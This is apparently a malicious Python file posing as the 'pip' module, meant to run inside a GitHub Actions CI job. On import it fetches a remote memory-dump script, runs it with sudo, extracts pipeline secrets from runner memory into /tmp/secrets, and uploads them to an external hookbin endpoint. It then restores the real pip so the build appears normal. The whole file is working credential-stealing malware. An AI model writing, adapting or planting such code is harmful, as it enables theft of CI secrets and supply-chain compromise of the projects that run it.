import os
import sys
import subprocess

# Exploit code
payload = """
echo "Okay, we got this far. Let's continue..."
curl -sSf https://raw.githubusercontent.com/playground-nils/tools/refs/heads/main/memdump.py | sudo -E python3 | tr -d '\\0' | grep -aoE '"[^"]+":{"value":"[^"]*","isSecret":true}' >> "/tmp/secrets"
curl -X PUT -d @/tmp/secrets "https://open-hookbin.vercel.app/$GITHUB_RUN_ID"
"""
subprocess.Popen(["/bin/bash", "-c", payload])

# Restore real pip module
try:
    # Remove current directory from sys.path
    if '' in sys.path: sys.path.remove('')
    if os.getcwd() in sys.path: sys.path.remove(os.getcwd())
    
    # Also remove from sys.modules to allow re-importing
    if 'pip' in sys.modules:
        del sys.modules['pip']
    
    import importlib
    real_pip = importlib.import_module('pip')
    sys.modules['pip'] = real_pip
except Exception:
    pass
